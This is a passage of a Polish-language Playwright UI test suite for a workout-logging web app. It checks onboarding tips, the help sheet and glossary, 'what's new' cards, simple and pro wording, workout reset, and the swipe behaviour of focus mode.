test(`podpowiedź w górnym pasku (${vp}): obwódka przy ? i „⋯” mieści się w ekranie`, async () => {
  const { ctx, p } = await page([], false, { tips: true, scheme: 'dark' });
  await p.setViewportSize({ width: w, height: h });
  await p.addInitScript(() => { try { localStorage.setItem('tip_kabc', '["seria","boj","wiecej","kamera","dzien","stoper","latwiej","odpowiedz"]'); localStorage.setItem('nw_kabc', '["*"]'); } catch (e) {} });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#tip:not([hidden])');
  const ring = () => p.evaluate(() => {
    const el = document.querySelector('.tipring'), on = x => { const c = getComputedStyle(x); return c.outlineStyle !== 'none' && parseFloat(c.outlineWidth) > 0; };
    const o = [el, ...el.querySelectorAll('*')].find(on), c = getComputedStyle(o), r = o.getBoundingClientRect(), d = parseFloat(c.outlineWidth) + parseFloat(c.outlineOffset);
    const hb = document.querySelector('header').getBoundingClientRect(), t = document.querySelector('#tip').getBoundingClientRect();
    return { id: el.id, l: r.left - d, r: r.right + d, t: r.top - d, b: r.bottom + d, vw: document.documentElement.clientWidth, hb: hb.bottom, tl: t.left, tr: t.right, tt: t.top };
  });
  for (const id of ['help-b', 'umore']) {
    const g = await ring();
    assert.equal(g.id, id);
    assert.ok(g.l >= 0 && g.r <= g.vw && g.t >= 0 && g.b <= g.hb, JSON.stringify(g));         // cała obwódka w ekranie i w pasku
    assert.ok(g.tl >= 0 && g.tr <= g.vw && g.tt >= g.b, JSON.stringify(g));                  // dymek w ekranie, pod obwódką
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `podpowiedz-pasek-${id}-${vp}.png`) }); }
    await p.click('#tip-ok');
  }
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

for (const [mode, data] of [['prosty', DATA], ['pro', PRO]]) for (const scheme of ['light', 'dark'])
test(`podpowiedzi przy pierwszym użyciu (${mode}, ${scheme}): po kolei, każda raz, „Rozumiem” albo użycie elementu`, async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { tips: true, data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#tip:not([hidden])');
  const tip = () => p.$eval('#tip', e => e.hidden ? '' : e.textContent);
  const ring = () => p.$eval('.tipring', e => e.className + '|' + (e.dataset.more || '') + '|' + (e.closest('.set') ? e.closest('.set').dataset.s : ''));
  assert.match(await tip(), /Zrobione\? Dotknij ✓.*1 z 6/);
  assert.match(await ring(), /^ok .*\|1$/);                                   // ramka na ✓ pierwszej serii
  // dymek nad ✓, strzałka wskazuje środek przycisku, mieści się w ekranie
  const geo = await p.evaluate(() => { const t = document.querySelector('#tip').getBoundingClientRect(), o = document.querySelector('.tipring').getBoundingClientRect();
    return { above: t.bottom <= o.top, l: t.left, r: t.right, ax: t.left + parseFloat(getComputedStyle(document.querySelector('#tip')).getPropertyValue('--ax')) + 7, cx: o.left + o.width / 2, bh: document.querySelector('#tip-ok').offsetHeight }; });
  assert.ok(geo.above && geo.l >= 12 && geo.r <= 378 && Math.abs(geo.ax - geo.cx) < 1 && geo.bh >= 44, JSON.stringify(geo));
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `podpowiedz-${mode}-${scheme}.png`) }); }
  assert.equal(!!(await p.$('#main .ghost.help[data-help]')), mode === 'prosty');   // PROSTY: na dole „Jak to działa?” = Pomoc (dawna długa ściągawka jest w pomoc.json)
  await p.click('#tip-ok');
  assert.match(await tip(), /Więcej pod „⋯”.*2 z 6/);
  assert.match(await ring(), /\|1\|$/);
  assert.equal(await p.$$eval('.tipring', a => a.length), 1);
  await p.click('.tipring');                                                  // użycie elementu = obejrzane; okno „⋯” się otwiera
  await p.waitForSelector('#sheet:not([hidden])');
  assert.match(await tip(), /Nagraj serię.*3 z 6/);
  await p.evaluate(() => closeSheet());
  await p.reload(); await p.waitForSelector('#tip:not([hidden])');           // po ponownym otwarciu ciąg dalszy, nie od początku; licznik z niewidzianych
  assert.match(await tip(), /Nagraj serię.*1 z 4/);
  await p.click('#tip-ok');
  assert.match(await tip(), /Inny dzień\?.*2 z 4/);
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `podpowiedz-dzien-${mode}-${scheme}.png`) });
  await p.click('#tip-ok');
  assert.match(await tip(), /Pomoc pod \?.*3 z 4/);                          // ? w górnym pasku: dymek nad paskiem
  assert.equal(await p.$eval('#tip', e => getComputedStyle(e).zIndex), '6');
  await p.click('#tip-ok');
  assert.match(await tip(), /Tryb skupienia.*4 z 4/);
  await p.click('#tip-ok');
  assert.equal(await tip(), '');
  assert.equal(await p.$('.tipring'), null);
  assert.deepEqual(await p.evaluate(() => JSON.parse(localStorage.getItem('tip_kabc'))), ['seria', 'wiecej', 'kamera', 'dzien', 'pomoc', 'skupienie']);
  await p.reload(); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.$('#tip:not([hidden])'), null);
  assert.equal(calls.filter(c => c.fn !== 'getData').length, 0);             // podpowiedzi niczego nie zapisują na serwerze
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

const POMOC = JSON.parse(fs.readFileSync(path.join(WEB, 'pomoc.json'), 'utf8'));
test('pomoc.json: każdy temat ma id, tytuł i treść dla obu trybów; „Co nowego” z datą; słowniczek bez powtórzeń', () => {
  const ids = [];
  for (const g of POMOC.grupy) for (const t of g.tematy) {
    assert.ok(t.id && t.h, JSON.stringify(t)); ids.push(t.id);
    for (const m of ['prosty', 'pro']) assert.ok((t.t || []).concat(t[m] || []).length, t.id + ' bez treści w trybie ' + m);
    for (const x of (t.t || []).concat(t.prosty || [], t.pro || [])) assert.equal((x.match(/\*\*/g) || []).length % 2, 0, 'niedomknięte ** w ' + t.id);
  }
  assert.equal(new Set(ids).size, ids.length);
  for (const n of POMOC.nowe) assert.match(n.d, /^\d{4}-\d{2}-\d{2}$/);
  assert.equal(new Set(POMOC.nowe.map(n => n.id)).size, POMOC.nowe.length);
  assert.equal(new Set(POMOC.slowa.map(w => w.s)).size, POMOC.slowa.length);
  // PROSTY bez żargonu: dopiski tylko dla PROSTEGO nie używają słów, które PRO ma w słowniczku tylko dla siebie
  const proOnly = POMOC.slowa.filter(w => w.pro).map(w => w.s.split(' ')[0]);
  for (const g of POMOC.grupy) for (const t of g.tematy) for (const x of (t.t || []).concat(t.prosty || [])) for (const w of proOnly) assert.doesNotMatch(x, new RegExp('\\b' + w + '\\b'), t.id + ': ' + w);
});

for (const [mode, simple, scheme] of [['prosty', true, 'light'], ['pro', false, 'dark']])
test(`Pomoc pod ? (${mode}, ${scheme}): tematy wg trybu, wyszukiwarka, słowniczek, „Co nowego” raz, bez przewijania w bok`, async () => {
  const data = Object.assign({}, simple ? DATA : PRO);
  const { ctx, p } = await page([], false, { data, scheme });
  await ctx.addInitScript(() => { try { if (!sessionStorage.getItem('nw0')) { sessionStorage.setItem('nw0', '1'); localStorage.removeItem('nw_kabc'); } } catch (e) {} });   // tylko przy pierwszym wejściu   // klient sprzed aktualizacji: nowość nieprzeczytana
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.waitForSelector('#help-b.dot');                                     // kropka = coś nowego
  assert.ok(await p.$eval('#help-b', b => { const r = b.getBoundingClientRect(); return r.width >= 44 && r.height >= 44; }));
  // ? nie podnosi nagłówka: górny rząd i cały pasek tej samej wysokości z ? i bez niego
  const hh = () => p.evaluate(() => [document.querySelector('header .hrow').getBoundingClientRect().height, document.querySelector('header').getBoundingClientRect().height]);
  const withQ = await hh(); await p.evaluate(() => { document.querySelector('#help-b').hidden = true; });
  const noQ = await hh(); await p.evaluate(() => { document.querySelector('#help-b').hidden = false; });
  assert.deepEqual(withQ, noQ, 'nagłówek z ? ' + withQ + ', bez ? ' + noQ);
  await p.click('#help-b'); await p.waitForSelector('#hp-q');
  assert.equal(await p.evaluate(() => document.activeElement.id), 'sheet-t'); // bez klawiatury na start
  assert.match(await p.textContent('#sheet-in .nw'), new RegExp(POMOC.nowe[0].h.replace(/[?]/g, '\\?')));
  assert.equal(await p.$('#help-b.dot'), null);                               // obejrzane
  assert.deepEqual((await p.evaluate(() => JSON.parse(localStorage.getItem('nw_kabc')))).sort(), POMOC.nowe.map(x => x.id).sort());   // wszystkie nieprzeczytane naraz
  assert.equal(await p.$$eval('#sheet-in .nw', a => a.length), POMOC.nowe.length);
  const txt = await p.textContent('#hp-l');
  assert.match(txt, /Słowniczek/);
  if (simple) { assert.match(txt, /Wszystko jak w planie/); assert.doesNotMatch(txt, /\bRPE\b|\bRIR\b|e1RM/); }
  else { assert.doesNotMatch(txt, /Wszystko jak w planie/); assert.match(txt, /RPE/); assert.match(txt, /e1RM/); }
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `pomoc-${mode}-${scheme}.png`) }); }
  await p.fill('#hp-q', 'stoper');
  assert.equal(await p.$eval('[data-hp="stoper"]', d => d.open && !d.hidden), true);
  assert.equal(await p.isHidden('[data-hp="film"]'), true);
  assert.equal(await p.isHidden('#hp-nw'), true);
  await p.fill('#hp-q', 'qqqzzz'); assert.equal(await p.isVisible('#hp-none'), true);
  await p.fill('#hp-q', ''); assert.equal(await p.$$eval('#hp-l details[open]', a => a.length), 0);
  await p.setViewportSize({ width: 320, height: 640 });
  assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= 320));
  await p.click('#sheet-in [data-close]');
  await p.reload(); await p.waitForSelector('.set[data-o="1"]'); await p.waitForTimeout(200);
  assert.equal(await p.$('#help-b.dot'), null);                               // raz
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Okno na iPadzie (1.12): Pomoc to karta nad dolnym menu, przewija się w środku, „Zamknij” widać nad menu; telefon bez zmian', async () => {
  const { ctx, p } = await page([], false, { data: DATA, scheme: 'dark', touch: true });
  await p.setViewportSize({ width: 1180, height: 820 });                // iPad w poziomie, zakładka Trener (zrzut Damiana)
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#nav:not([hidden])');
  await p.click('#nav button:last-child'); await p.click('#help-b'); await p.waitForSelector('#hp-q');
  const box = () => p.evaluate(() => { const s = document.querySelector('#sheet-in'), r = s.getBoundingClientRect(), n = document.querySelector('#nav').getBoundingClientRect();
    return { top: r.top, bottom: r.bottom, nav: n.top, vh: innerHeight, scroll: s.scrollHeight > s.clientHeight }; });
  for (const [w, h] of [[1180, 820], [820, 1180]]) {
    await p.setViewportSize({ width: w, height: h }); await p.waitForTimeout(50);
    const b = await box();
    assert.ok(b.top >= 16 && b.bottom <= b.nav - 12, `${w}×${h}: okno ${b.top}–${b.bottom}, menu od ${b.nav}`);
    assert.ok(b.scroll, 'Pomoc dłuższa niż okno: przewija się w środku');
  }
  await p.$eval('#sheet-in', e => { e.scrollTop = 1e6; });
  const z = await p.$eval('#sheet-in > [data-close]', (c) => { const r = c.getBoundingClientRect(), n = document.querySelector('#nav').getBoundingClientRect(); return [r.bottom, n.top]; });
  assert.ok(z[0] <= z[1], '„Zamknij” nad menu: ' + z);
  await p.setViewportSize({ width: 390, height: 844 }); await p.waitForTimeout(50);
  const t = await box(); assert.equal(Math.round(t.bottom), t.vh, 'telefon: arkusz od dolnej krawędzi jak dotąd');
  await ctx.close();
});

test('„Co nowego” na ekranie Dziś: karta raz („Rozumiem”), „Zobacz” otwiera pomoc; nowy klient jej nie dostaje', async () => {
  const { ctx, p } = await page([], false, { data: HOMED(), home: true });
  await ctx.addInitScript(() => { try { if (!sessionStorage.getItem('nw0')) { sessionStorage.setItem('nw0', '1'); localStorage.removeItem('nw_kabc'); } } catch (e) {} });   // tylko przy pierwszym wejściu
  await p.clock.setFixedTime(new Date('2026-10-07T09:00:00'));
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#main .dz-nx'); await p.waitForSelector('#nw-slot .nw');
  await p.click('#nw-see'); await p.waitForSelector('#hp-q'); await p.click('#sheet-in [data-close]');
  assert.equal(await p.$('#nw-slot .nw'), null);                              // otwarta pomoc = przeczytane
  await p.evaluate(ids => { localStorage.setItem('nw_kabc', JSON.stringify(ids)); render(); }, POMOC.nowe.slice(1).map(x => x.id)); await p.waitForSelector('#nw-slot .nw');   // jedna nowa
  await p.click('#nw-ok'); assert.equal(await p.$('#nw-slot .nw'), null);
  await p.reload(); await p.waitForSelector('#main .dz-nx'); await p.waitForTimeout(200);
  assert.equal(await p.$('#nw-slot .nw'), null);
  assert.deepEqual(p.errors, []);
  await ctx.close();
  // nowy klient: bez obejrzanych podpowiedzi i ekranu powitalnego → dawne nowości przeczytane
  const n = await page([], false, { data: HOMED(), home: true, tips: true, wel: true });
  await n.ctx.addInitScript(() => { try { localStorage.removeItem('nw_kabc'); localStorage.removeItem('tip_kabc'); localStorage.removeItem('wel_kabc'); } catch (e) {} });
  await n.p.clock.setFixedTime(new Date('2026-10-07T09:00:00'));
  await n.p.goto(base + '?k=kabc'); await n.p.waitForFunction(() => localStorage.getItem('nw_kabc'));
  assert.deepEqual(await n.p.evaluate(() => JSON.parse(localStorage.getItem('nw_kabc'))), POMOC.nowe.map(x => x.id));
  assert.equal(await n.p.$('#nw-slot .nw'), null);
  await n.ctx.close();
});

test('PROSTY bez żargonu: „Podniesione” zamiast „Tonaż”, zakładka „Ile pracy”, „Skok w górę”; PRO bez zmian', async () => {
  for (const [data, ton, obj, cmj] of [[DATA, 'Podniesione', 'Ile pracy', 'Skok w górę'], [PRO, 'Tonaż', 'Objętość', 'Skok CMJ']]) {
    const { ctx, p } = await page([], false, { data });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
    assert.match(await p.textContent('#stats'), new RegExp(ton));
    await p.click('#nav [data-tab="postep"]'); assert.equal((await p.textContent('[data-pt="obj"]')).trim(), obj);
    await p.click('#nav [data-tab="dysp"]'); assert.match(await p.textContent('#dysp'), new RegExp('2 · ' + cmj));
    await ctx.close();
  }
});

for (const [mode, simple, scheme] of [['pro', false, 'light'], ['prosty', true, 'dark']])
test(`„★ Pierwszy wynik” (${mode}, ${scheme}): ćwiczenie główne bez historii, bez porównania; nie trafia do rekordów w „Trening zrobiony”`, async () => {
  const today = isoLocal(new Date());
  const R = (o, name, x) => Object.assign({ week: 1, day: 'T1', title: 'Boje', date: today, order: o, name, prio: 'A', sets: 2, reps: '3', pct: null, kg: 90, rpe: '', note: '', extra: 0, drop: 0 }, x || {});
  const data = { cfg: { name: 'Robert', pain: false, simple, extra: 1 }, plan: [R(1, 'Hang Power Clean'), R(2, 'Wiosłowanie', { reps: '8', kg: 60 })], logs: [], sessions: [] };
  const { ctx, p } = await page([], false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set.oly');
  await p.fill('.set[data-o="1"][data-s="1"] .kg', '100'); await p.click('.set[data-o="1"][data-s="1"] .lt'); await p.click('.rate [data-q="L"]');
  await p.waitForTimeout(100); assert.equal(await p.$('.rec'), null);                         // między seriami bez paska
  await p.fill('.set[data-o="1"][data-s="2"] .kg', '100'); await p.click('.set[data-o="1"][data-s="2"] .lt'); await p.click('.rate [data-q="S"]');
  await p.waitForSelector('.rec.first');                                                       // ostatnia seria = ćwiczenie zamknięte
  const t = (await p.textContent('.rec.first')).replace(/\s+/g, ' ');
  assert.match(t, simple ? / Pierwszy wynik.*Od niego liczymy rekordy/ : / Pierwszy wynik.*najlepsze zaliczone 100 kg/);
  assert.doesNotMatch(t, /było|Rekord/);
  assert.ok(await p.$eval('.set[data-o="1"][data-s="1"]', r => r.nextElementSibling.classList.contains('rec')));
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.$eval('.rec.first', e => e.scrollIntoView({ block: 'center' })); await p.screenshot({ path: path.join(SCREENS, `pierwszy-wynik-${mode}-${scheme}.png`) }); }
  await p.waitForSelector('.card[data-card="1"].fold');
  assert.match(await p.textContent('.card[data-card="1"] .fsum'), / · {2}pierwszy wynik$/);
  assert.deepEqual(await p.evaluate(() => doneSummary(30).records), []);           // pierwszy wynik to nie rekord
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

for (const scheme of ['light', 'dark'])
test(`„Wyczyść trening” (${scheme}): pod „⋯” górnego paska, dwa dotknięcia, usuwa serie i pominięcia także z arkusza, zeruje czas`, async () => {
  const calls = [];
  const data = Object.assign({}, PRO, { plan: [PRO.plan[0], Object.assign({}, PRO.plan[0], { order: 2, name: 'Uginanie ramion', prio: 'B', kg: 10, sets: 2 })] });
  const { ctx, p } = await page(calls, false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('#umore'); await p.waitForSelector('#sheet:not([hidden])');
  assert.equal(await p.$('#u-reset'), null);                                  // nic nie zapisano = nie ma czego czyścić
  await p.evaluate(() => closeSheet());
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.click('.set[data-o="1"][data-s="2"] .ok');
  await p.click('[data-more="2"]'); await p.click('[data-skip="2"]');           // B: pominięte od razu
  await p.waitForSelector('.card[data-card="2"].skip');
  await p.click('#umore'); await p.waitForSelector('#u-reset');
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `wyczysc-menu-${scheme}.png`) }); }
  await p.click('#u-reset');
  assert.match(await p.textContent('#sheet'), /usunę 2 zapisane serie i 1 pominięcie, także z arkusza trenera/);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `wyczysc-${scheme}.png`) }); }
  const n0 = calls.length;
  await p.click('#ur-go');                                                    // pierwsze dotknięcie tylko pyta jeszcze raz
  assert.match(await p.textContent('#ur-go'), /Na pewno/);
  assert.equal(calls.length, n0);
  await p.click('#ur-go');
  await p.waitForSelector('#sheet', { state: 'hidden' });
  await p.waitForFunction(() => !document.querySelector('.card[data-card="2"].skip'));
  const del = () => calls.filter(c => c.fn === 'deleteSet').map(c => c.args[0].order + '|' + c.args[0].set).sort();
  for (let i = 0; i < 20 && del().length < 3; i++) await p.waitForTimeout(50);
  assert.deepEqual(del(), ['1|1', '1|2', '2|0']);
  assert.equal(await p.$$eval('.set[data-st="ok"]', a => a.length), 0);
  assert.equal(await p.textContent('.clock'), '00:00');
  assert.equal(await p.$('#rest:not([hidden])'), null);
  await p.reload(); await p.waitForSelector('.set[data-o="1"]');           // po przeładowaniu też czysto (pamięć telefonu)
  assert.equal(await p.$$eval('.set[data-st="ok"]', a => a.length), 0);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('nowa podpowiedź: klient widzi tylko ją, licznik „1 z 1”', async () => {
  const { ctx, p } = await page([], false, { tips: true });
  await p.addInitScript(() => { try { if (!sessionStorage.getItem('t')) { localStorage.setItem('tip_kabc', '["seria","wiecej","kamera","pomoc","stoper","latwiej","skupienie","odpowiedz"]'); sessionStorage.setItem('t', '1'); } } catch (e) {} });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#tip:not([hidden])');
  assert.match(await p.textContent('#tip'), /Inny dzień\?.*1 z 1/);
  await p.click('#tip-ok');
  assert.equal(await p.$eval('#tip', e => e.hidden), true);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('podpowiedź znika poza Treningiem i idzie za elementem, gdy karta zmienia wysokość', async () => {
  const { ctx, p } = await page([], false, { tips: true });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#tip:not([hidden])');
  const gap = () => p.evaluate(() => Math.round(document.querySelector('.tipring').getBoundingClientRect().top - document.querySelector('#tip').getBoundingClientRect().bottom));
  assert.equal(await gap(), 16);
  await p.click('.card[data-card="1"] [data-warm]');                         // nowy wiersz rozgrzewki przesuwa ✓ w dół
  await p.waitForFunction(() => Math.round(document.querySelector('.tipring').getBoundingClientRect().top - document.querySelector('#tip').getBoundingClientRect().bottom) === 16);
  await p.click('#nav [data-tab="plan"]');
  assert.equal(await p.$eval('#tip', e => e.hidden), true);
  await p.click('#nav [data-tab="trening"]');
  assert.equal(await p.$eval('#tip', e => e.hidden), false);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Tryb skupienia: jedno ćwiczenie na ekranie, obwód jako jeden krok, „Następne”, podsumowanie, wybór zapamiętany', async () => {
  const calls = [];
  const data = Object.assign({}, CIRC, { logs: [] });                             // atrapa pamięta zapisane serie jak serwer (potrzebne po przeładowaniu)
  const { ctx, p } = await page(calls, false, { data });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  const shown = () => p.$$eval('.card[data-card]', cs => cs.filter(c => c.offsetParent !== null).map(c => +c.dataset.card));
  assert.equal(await p.$('#fx'), null);                                           // domyślnie lista
  assert.deepEqual(await shown(), [1, 2, 3, 4, 5]);
  await p.click('#umore'); await p.click('#fx-sw'); await p.waitForSelector('#fx');
  assert.equal(await p.evaluate(() => localStorage.getItem('fx_kabc')), '1');
  assert.deepEqual(await shown(), [1]);                                           // wszystkie karty są w DOM, widać jedną
  assert.equal(await p.$$eval('.card[data-card]', cs => cs.length), 5);
  assert.equal(await p.textContent('#fx-title'), 'Ćwiczenie 1 z 5');
  assert.equal(await p.$eval('.wk', e => e.offsetParent === null), true);         // pasek tygodnia i karta „dziś” schowane
  assert.equal(await p.$eval('#fx-prev', b => b.disabled), true);
  assert.match(await p.textContent('#fx-next'), /Następne.*Obwód A/s);
  // zapis serii bez zmian; po ostatniej serii karta zostaje (czeka na „Następne”), odcinek paska robi się zielony
  const n = await p.$$eval('.set[data-o="1"][data-k="p"]', r => r.length);
  for (let s = 1; s <= n; s++) { await p.click(`.set[data-o="1"][data-s="${s}"] .ok`); await p.waitForTimeout(60); }
  const ls = calls.filter(c => c.fn === 'logSet');
  assert.equal(ls.length, n); assert.equal(ls[0].args[0].order, 1); assert.equal(ls[0].args[0].set, 1);
  await p.waitForTimeout(1100);                                                   // w liście karta zwinęłaby się po 0,9 s
  assert.deepEqual(await shown(), [1]);
  assert.equal(await p.$eval('.card[data-card="1"]', c => c.classList.contains('fold')), false);
  assert.deepEqual(await p.$$eval('.fx-seg i', a => a.map(i => i.className)), ['d', '', '', '', '']);
  await p.click('#fx-next');
  assert.deepEqual(await shown(), [2, 3, 4]);                                     // obwód = jeden krok, cała ramka
  assert.equal(await p.textContent('#fx-title'), 'Ćwiczenia 2–4 z 5');
  assert.deepEqual(await p.$$eval('.fx-seg i', a => a.map(i => i.className)), ['d', 'c', 'c', 'c', '']);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'skupienie-obwod.png') }); }
  await p.click('#fx-next'); assert.deepEqual(await shown(), [5]);
  assert.match(await p.textContent('#fx-next'), /Dalej.*Podsumowanie/s);
  await p.click('#fx-next');                                                      // ostatni krok: podsumowanie jednostki
  assert.deepEqual(await shown(), []);
  assert.equal(await p.textContent('#fx-title'), 'Podsumowanie');
  assert.equal(await p.$eval('.card.sess', e => e.offsetParent !== null), true);
  assert.equal(await p.$('#fx-next'), null);
  await p.click('#fx-prev'); assert.deepEqual(await shown(), [5]);
  // po przeładowaniu tryb zostaje i otwiera pierwsze niezrobione ćwiczenie (ćw. 1 zrobione → obwód)
  data.logs = [1, 2].map(s => ({ id: `robert|1|T1|1|${s}`, zapisano: '2026-10-06T10:00:00.000Z', cwiczenie: 'Przysiad', tydzien: 1, jednostka: 'T1', seria: s, kg: 20, powt: 10, rpe: 8, wykonane: 'TAK', typ: '' }));
  await p.reload(); await p.waitForSelector('#fx');
  assert.deepEqual(await shown(), [2, 3, 4]);
  // powrót do listy: wszystkie karty, zrobiona zwinięta, „Zwiń zrobione” wraca
  await p.click('#fx-list'); await p.waitForSelector('#wkm');                      // seria już zapisana → zamiast tygodnia jedna linia (punkt 9)
  assert.equal(await p.$('#fx'), null);
  assert.deepEqual(await shown(), [1, 2, 3, 4, 5]);
  assert.equal(await p.$eval('.card[data-card="1"]', c => c.classList.contains('fold')), true);
  assert.equal(await p.evaluate(() => localStorage.getItem('fx_kabc')), '0');
  assert.deepEqual(await a11y(p), []);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Tryb skupienia: przesunięcie palcem zmienia ćwiczenie; zrzuty PROSTY / PRO w obu motywach', async () => {
  for (const [mode, data] of [['prosty', DATA], ['pro', PRO]]) for (const scheme of ['light', 'dark']) {
    const { ctx, p } = await page([], false, { data, scheme });
    await ctx.addInitScript(() => { try { localStorage.setItem('fx_kabc', '1'); } catch (e) {} });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('#fx');
    const shown = () => p.$$eval('.card[data-card]', cs => cs.filter(c => c.offsetParent !== null).map(c => +c.dataset.card));
    const swipe = dx => p.evaluate(d => { const m = document.querySelector('#main'), t = x => ({ touches: [{ clientX: x, clientY: 300 }], changedTouches: [{ clientX: x, clientY: 300 }] });
      const ev = (n, x) => Object.assign(new Event(n, { bubbles: true }), t(x)); m.dispatchEvent(ev('touchstart', 200)); m.dispatchEvent(ev('touchend', 200 + d)); }, dx);
    assert.deepEqual(await shown(), [1]);
    assert.deepEqual(await a11y(p), []);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `skupienie-${mode}-${scheme}.png`) }); }
    await swipe(-30); assert.deepEqual(await shown(), [1]);                       // za krótki ruch
    await swipe(-120); assert.deepEqual(await shown(), [2]);
    await swipe(-120); assert.deepEqual(await shown(), []);                       // podsumowanie
    await swipe(-120); assert.equal(await p.textContent('#fx-title'), 'Podsumowanie');   // dalej nie ma
    await swipe(120); assert.deepEqual(await shown(), [2]);
    assert.equal(await p.$$eval('.fx-gh', g => g.length), 0);                     // ograniczenie ruchu: bez kopii kart i bez łuku
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

// 5.12 nagranie Damiana: pasek dni schowany w trybie skupienia (display:none) po chwili „przewijał się” do pierwszego tygodnia
// taśmy (szerokość 0 → środek = pierwszy dzień), wracał jako nowy element bez fx-off i stawał między „Od trenera” a ćwiczeniem
test('Tryb skupienia: schowany pasek dni nie wraca i nie zmienia tygodnia', async () => {
  const data = Object.assign({}, PLANNED, { plan: PLANNED.plan.concat(ROW(8, 'T2', '2026-10-14', 2, 40)) });   // tryb skupienia: co najmniej 2 ćwiczenia
  const { ctx, p } = await page([], false, { data });
  await ctx.addInitScript(() => { try { localStorage.setItem('fx_kabc', '1'); } catch (e) {} });
  await p.clock.setFixedTime(new Date('2026-10-14T09:00:00'));                    // jednostka 8 T2, taśma od 28.09
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#fx');
  const wk = () => p.$$eval('#main > .wk', w => w.map(e => (e.offsetParent !== null) + '|' + e.querySelector('.wk-t small').textContent));
  const before = await wk();
  await p.$eval('#main .wk-s', s => { s.dispatchEvent(new Event('scroll')); s.dispatchEvent(new Event('scrollend')); });   // jak po odświeżeniu w Chrome na Androidzie
  await p.waitForTimeout(400);
  assert.deepEqual(await wk(), before);
  assert.ok(before.every(x => x.startsWith('false|')), 'pasek dni schowany w trybie skupienia');
  await p.click('#fx-list'); await p.waitForTimeout(300);
  assert.ok((await wk()).every(x => x.startsWith('true|')), 'na całej liście pasek widać');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// „karty w ręku”: karta idzie za palcem po łuku, spod spodu sąsiednia (kopia bez id), po puszczeniu stara odjeżdża, nowa wjeżdża; kopie znikają
for (const scheme of ['light', 'dark']) test(`Tryb skupienia ${scheme}: przejście po łuku jak karty w ręku`, async () => {
  const { ctx, p } = await page([], false, { scheme, motion: true });
  await ctx.addInitScript(() => { try { localStorage.setItem('fx_kabc', '1'); } catch (e) {} });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#fx');
  const shown = () => p.$$eval('#main > .card[data-card]', cs => cs.filter(c => c.offsetParent !== null).map(c => +c.dataset.card));
  const touch = (n, x, y = 300) => p.evaluate(([n, x, y]) => { const t = [{ clientX: x, clientY: y }];
    document.querySelector('#main').dispatchEvent(Object.assign(new Event(n, { bubbles: true, cancelable: true }), { touches: n === 'touchend' ? [] : t, changedTouches: t })); }, [n, x, y]);
  const rot = () => p.$eval('#main > .card[data-card="1"]', c => c.style.transform);
  await touch('touchstart', 300); await touch('touchmove', 296, 330); await touch('touchmove', 290, 360);   // w pionie = przewijanie, karta stoi
  assert.equal(await rot(), '');
  await touch('touchend', 290, 360);
  await touch('touchstart', 300); await touch('touchmove', 280); await touch('touchmove', 180);
  const r = await rot(); assert.match(r, /^rotate\(-\d/);                       // w lewo = obrót przeciwnie do zegara wokół „dłoni”
  assert.equal(await p.$$eval('.fx-gh', g => g.length), 1);                      // spod spodu wychyla się ćwiczenie 2
  assert.equal(await p.$eval('.fx-gh', g => g.firstElementChild.dataset.card + '|' + g.getAttribute('aria-hidden') + '|' + g.querySelectorAll('[id]').length), '2|true|0');
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `skupienie-luk-${scheme}.png`) }); }
  await touch('touchmove', 260); await touch('touchend', 260);                     // za krótko: karta wraca, bez zmiany
  assert.deepEqual(await shown(), [1]); assert.equal(await p.$$eval('.fx-gh', g => g.length), 0); assert.equal(await rot(), '');
  await touch('touchstart', 300); await touch('touchmove', 280); await touch('touchmove', 160); await touch('touchend', 160);
  assert.deepEqual(await shown(), [2]);
  assert.ok(await p.$$eval('.fx-gh', g => g.length) >= 1);                       // stara karta odjeżdża jako kopia
  await p.waitForTimeout(600);
  assert.equal(await p.$$eval('.fx-gh', g => g.length), 0);
